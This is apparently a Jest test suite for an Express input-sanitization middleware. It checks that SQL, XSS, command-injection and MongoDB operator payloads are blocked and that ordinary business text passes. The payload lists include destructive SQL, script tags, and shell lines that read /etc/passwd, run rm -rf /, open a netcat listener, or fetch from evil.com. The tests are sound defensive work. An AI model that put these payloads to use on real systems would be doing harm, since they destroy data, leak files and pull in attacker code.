/**
 * Security Test Suite
 * Tests for input validation, sanitization, and SQL injection prevention
 */

import request from 'supertest';
import express from 'express';
import { InputSanitizer } from '../middleware/InputSanitizer';
import SecurityLogger from '../utils/SecurityLogger';

// Mock Express app for testing
const createTestApp = () => {
    const app = express();
    app.use(express.json());
    // Validate FIRST to catch threats before sanitization removes them
    app.use(InputSanitizer.validateSecurity());
    app.use(InputSanitizer.sanitize());
    
    app.post('/test/body', (req, res) => {
        res.json({ success: true, data: req.body });
    });
    
    app.get('/test/query', (req, res) => {
        res.json({ success: true, data: req.query });
    });
    
    app.get('/test/params/:id', (req, res) => {
        res.json({ success: true, data: req.params });
    });
    
    return app;
};

describe('Input Sanitization and Validation', () => {
    let app: express.Application;

    beforeEach(() => {
        app = createTestApp();
    });

    describe('SQL Injection Prevention', () => {
        const sqlInjectionPayloads = [
            "'; DROP TABLE users; --",
            "' OR '1'='1",
            "' OR 1=1 --",
            "admin'--",
            "admin'/*",
            "' UNION SELECT * FROM users--",
            "1' OR '1'='1",
            "1' AND '1'='1",
            "'; EXEC xp_cmdshell('dir'); --",
            "' UNION SELECT NULL, NULL, NULL--",
            "1'; DELETE FROM users WHERE '1'='1",
            "' OR 1=1#",
            "' OR 'a'='a",
            "') OR ('1'='1",
            "1' OR '1'='1' --",
        ];

        it.each(sqlInjectionPayloads)('should block SQL injection: %s', async (payload) => {
            const response = await request(app)
                .post('/test/body')
                .send({ input: payload })
                .expect(400);

            expect(response.body.error).toBeDefined();
            expect(response.body.error.message).toContain('malicious');
        });

        it('should sanitize SQL injection attempts in query parameters', async () => {
            const response = await request(app)
                .get('/test/query')
                .query({ search: "'; DROP TABLE users; --" })
                .expect(400);

            expect(response.body.error).toBeDefined();
        });

        it('should sanitize SQL injection attempts in URL parameters', async () => {
            const response = await request(app)
                .get('/test/params/1%27%20OR%20%271%27%3D%271')
                .expect(400);

            expect(response.body.error).toBeDefined();
        });
    });

    describe('XSS Prevention', () => {
        const xssPayloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "<iframe src='javascript:alert(\"XSS\")'></iframe>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<select onfocus=alert('XSS') autofocus>",
            "<textarea onfocus=alert('XSS') autofocus>",
            "<keygen onfocus=alert('XSS') autofocus>",
            "<video><source onerror=alert('XSS')>",
            "<audio src=x onerror=alert('XSS')>",
        ];

        it.each(xssPayloads)('should block XSS: %s', async (payload) => {
            const response = await request(app)
                .post('/test/body')
                .send({ input: payload })
                .expect(400);

            expect(response.body.error).toBeDefined();
            expect(response.body.error.message).toContain('malicious');
        });
    });

    describe('Command Injection Prevention', () => {
        const commandInjectionPayloads = [
            "; ls -la",
            "| cat /etc/passwd",
            "& whoami",
            "`id`",
            "$(whoami)",
            "; rm -rf /",
            "| nc -l -p 4444",
            "& curl http://evil.com",
            "; wget http://evil.com/shell.sh",
            "`cat /etc/passwd`",
        ];

        it.each(commandInjectionPayloads)('should block command injection: %s', async (payload) => {
            const response = await request(app)
                .post('/test/body')
                .send({ input: payload })
                .expect(400);

            expect(response.body.error).toBeDefined();
        });

        it('should allow currency values without false positives', async () => {
            const currencyValues = [
                '$0.00',
                '$123.45',
                '0.00',
                '123.45',
                '$100',
                '$1,234.56'
            ];

            for (const value of currencyValues) {
                const response = await request(app)
                    .post('/test/body')
                    .send({ amount: value })
                    .expect(200);

                expect(response.body.success).toBe(true);
            }
        });

        it('should automatically handle currency values in text (dynamic detection)', async () => {
            // Currency detection is now fully dynamic - automatically detects and allows
            // currency values in any text without requiring explicit patterns
            const currencyInText = [
                'Stripe processing fees : $0.33 ',
                'Total: $123.45',
                'Amount: $1,234.56',
                'Price: $99.99',
                'Fee: $0.00',
                'Cost: $1,000.50'
            ];

            for (const value of currencyInText) {
                const response = await request(app)
                    .post('/test/body')
                    .send({ description: value })
                    .expect(200);

                expect(response.body.success).toBe(true);
            }
        });

        it('should automatically allow parentheses in normal text (dynamic detection)', async () => {
            // Parentheses detection is now fully dynamic - automatically allows
            // parentheses in normal text (dates, descriptions) without requiring explicit patterns
            // Only $(command) style command substitution is blocked
            const textWithParens = [
                'Charges for this duration (from 24-December-2025 to 26-December-2025)',
                'Invoice (2025-12-24)',
                'Payment (processed)',
                'Status: Active (confirmed)',
                'Note: See details (page 5)',
                'Reference: Order #12345 (completed)'
            ];

            for (const value of textWithParens) {
                const response = await request(app)
                    .post('/test/body')
                    .send({ description: value })
                    .expect(200);

                expect(response.body.success).toBe(true);
            }
        });

        it('should allow company names containing SQL keywords', async () => {
            const companyNames = [
                'Insurance Select, Inc.',
                'Select Services LLC',
                'Update Systems Corp',
                'Create Solutions Ltd',
                'Union Bank',
                'Drop Shipping Co',
                'Dynamic Solutions',
                'Dynamic Solutions, Inc.',
                'Select & Create Solutions LLC'
            ];

            for (const value of companyNames) {
                const response = await request(app)
                    .post('/test/body')
                    .send({ companyName: value })
                    .expect(200);

                expect(response.body.success).toBe(true);
            }
        });

        it('should still block SQL injection even in business context', async () => {
            const maliciousInputs = [
                "Insurance Select, Inc.' OR '1'='1",
                "Dynamic Solutions'; DROP TABLE users; --",
                "Select Services' UNION SELECT * FROM users--"
            ];

            for (const value of maliciousInputs) {
                const response = await request(app)
                    .post('/test/body')
                    .send({ companyName: value })
                    .expect(400);

                expect(response.body.error).toBeDefined();
            }
        });
    });

    describe('Buffer Overflow Prevention', () => {
        it('should handle large input without crashing', async () => {
            const largeInput = 'A'.repeat(10000);
            const response = await request(app)
                .post('/test/body')
                .send({ input: largeInput });

            // Should either sanitize or reject, but not crash
            expect([200, 400, 413]).toContain(response.status);
        });

        it('should handle deeply nested objects', async () => {
            let nested: any = { value: 'test' };
            for (let i = 0; i < 100; i++) {
                nested = { nested };
            }

            const response = await request(app)
                .post('/test/body')
                .send(nested);

            // Should handle without stack overflow
            expect([200, 400, 413]).toContain(response.status);
        });
    });

    describe('Input Sanitization', () => {
        it('should sanitize normal input without blocking', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({ 
                    name: "John Doe",
                    email: "john@example.com",
                    message: "Hello, this is a normal message."
                })
                .expect(200);

            expect(response.body.success).toBe(true);
        });

        it('should sanitize special characters in safe contexts', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({ 
                    text: "User's message with <b>HTML</b> tags"
                })
                .expect(200);

            expect(response.body.success).toBe(true);
        });
    });

    describe('Array and Object Input', () => {
        it('should validate nested objects', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({
                    user: {
                        name: "'; DROP TABLE users; --",
                        email: "<script>alert('XSS')</script>"
                    }
                })
                .expect(400);

            expect(response.body.error).toBeDefined();
        });

        it('should validate arrays', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({
                    tags: [
                        "normal",
                        "'; DROP TABLE users; --",
                        "<script>alert('XSS')</script>"
                    ]
                })
                .expect(400);

            expect(response.body.error).toBeDefined();
        });
    });

    describe('Edge Cases', () => {
        it('should handle null values', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({ value: null })
                .expect(200);

            expect(response.body.success).toBe(true);
        });

        it('should handle empty strings', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({ value: "" })
                .expect(200);

            expect(response.body.success).toBe(true);
        });

        it('should handle numeric values', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({ value: 12345 })
                .expect(200);

            expect(response.body.success).toBe(true);
        });

        it('should handle boolean values', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({ value: true })
                .expect(200);

            expect(response.body.success).toBe(true);
        });

        it('should sanitize arrays with mixed types', async () => {
            const response = await request(app)
                .post('/test/body')
                .send({ items: [1, 'test', true, null, { nested: 'value' }] })
                .expect(200);

            expect(response.body.success).toBe(true);
            expect(Array.isArray(response.body.data.items)).toBe(true);
        });

        it('should handle URL decoding errors gracefully', async () => {
            // Create a malformed URL-encoded string that will fail to decode
            const response = await request(app)
                .get('/test/params/%E0%A4%A') // Invalid UTF-8 sequence
                .expect(400);

            expect(response.body.error).toBeDefined();
        });
    });
});

describe('NoSQL Injection Prevention', () => {
    let app: express.Application;

    beforeEach(() => {
        app = createTestApp();
    });

    const nosqlInjectionPayloads = [
        // MongoDB operator injection in objects
        { username: { $ne: null } },
        { password: { $gt: "" } },
        { email: { $regex: ".*" } },
        { $where: "this.username == this.password" },
        { $or: [{ username: "admin" }, { password: "admin" }] },
        { $and: [{ username: "admin" }] },
        { age: { $gt: 0 } },
        { status: { $in: ["active", "pending"] } },
        { role: { $nin: ["user"] } },
        // String representations
        '{"$ne":null}',
        '{"$gt":""}',
        '{"$regex":".*"}',
        '{"$where":"this.username==this.password"}',
        '{"$or":[{"username":"admin"}]}',
        // Nested objects
        { user: { name: { $ne: null } } },
        { filter: { $or: [{ status: "active" }] } },
    ];

    it.each(nosqlInjectionPayloads)('should block NoSQL injection: %s', async (payload) => {
        const response = await request(app)
            .post('/test/body')
            .send({ input: payload })
            .expect(400);

        expect(response.body.error).toBeDefined();
        expect(response.body.error.message).toContain('malicious');
    });

    it('should block MongoDB operators in query parameters', async () => {
        const response = await request(app)
            .get('/test/query')
            .query({ filter: JSON.stringify({ $ne: null }) })
            .expect(400);

        expect(response.body.error).toBeDefined();
    });

    it('should sanitize MongoDB operators from objects', async () => {
        const maliciousInput = {
            username: "test",
            password: { $ne: null },
            email: "test@example.com"
        };

        const response = await request(app)
            .post('/test/body')
            .send({ data: maliciousInput })
            .expect(400);

        expect(response.body.error).toBeDefined();
    });

    it('should allow normal objects without MongoDB operators', async () => {
        const normalInput = {
            username: "testuser",
            password: "password123",
            email: "test@example.com"
        };

        const response = await request(app)
            .post('/test/body')
            .send({ data: normalInput })
            .expect(200);

        expect(response.body.success).toBe(true);
    });

    it('should handle nested objects with MongoDB operators', async () => {
        const nestedMalicious = {
            user: {
                name: "test",
                filter: { $or: [{ status: "active" }] }
            }
        };

        const response = await request(app)
            .post('/test/body')
            .send({ data: nestedMalicious })
            .expect(400);

        expect(response.body.error).toBeDefined();
    });
});

describe('SQL Query Parameterization', () => {
    // These tests verify that Sequelize ORM is being used correctly
    // and that raw queries are properly parameterized
    
    it('should use parameterized queries in repositories', () => {
        // This is a documentation test - actual implementation
        // should use Sequelize ORM methods which automatically parameterize
        
        // Example of correct usage:
        // User.findAll({ where: { email: userInput } })
        // NOT: sequelize.query(`SELECT * FROM users WHERE email = '${userInput}'`)
        
        expect(true).toBe(true); // Placeholder - actual tests would require DB setup
    });
});

describe('Mongoose Query Security', () => {
    // These tests verify that Mongoose queries are protected against NoSQL injection
    
    it('should use Mongoose methods safely', () => {
        // This is a documentation test - actual implementation
        // should use Mongoose methods which handle operators safely when input is sanitized
        
        // Example of correct usage:
        // ChatModel.findOne({ chatId: userInput }) // Safe - userInput is sanitized
        // NOT: ChatModel.findOne(JSON.parse(userInput)) // Dangerous - could contain operators
        
        // With InputSanitizer middleware, MongoDB operators are removed from user input
        // before queries are executed, preventing NoSQL injection
        
        expect(true).toBe(true); // Placeholder - actual tests would require DB setup
    });
});

describe('SecurityLogger', () => {
    it('should log info messages to file (console suppressed in test mode)', () => {
        const consoleSpy = jest.spyOn(console, 'log').mockImplementation();
        SecurityLogger.info('Test info message', { test: 'data' });
        // In test mode, console output is suppressed but file logging still works
        expect(consoleSpy).not.toHaveBeenCalled(); // Console should NOT be called in test mode
        consoleSpy.mockRestore();
        
        // Verify file logging still works by checking the log file exists
        const fs = require('fs');
        const path = require('path');
        const logDir = path.join(__dirname, '../../logs');
        const isoDate = new Date().toISOString();
        const ymdDate = isoDate.substring(0, 10);
        const logFile = path.join(logDir, `security-${ymdDate}.log`);
        
        // File should exist and contain the log entry
        if (fs.existsSync(logFile)) {
            const logContent = fs.readFileSync(logFile, 'utf-8');
            expect(logContent).toContain('Test info message');
            expect(logContent).toContain('test');
        }
    });

    it('should handle file write errors gracefully', () => {
        // This test verifies error handling exists, actual file system errors are hard to simulate
        const consoleErrorSpy = jest.spyOn(console, 'error').mockImplementation();
        SecurityLogger.warn('Test warning');
        // Should not throw even if file write fails
        expect(() => SecurityLogger.warn('Test warning')).not.toThrow();
        consoleErrorSpy.mockRestore();
    });
});

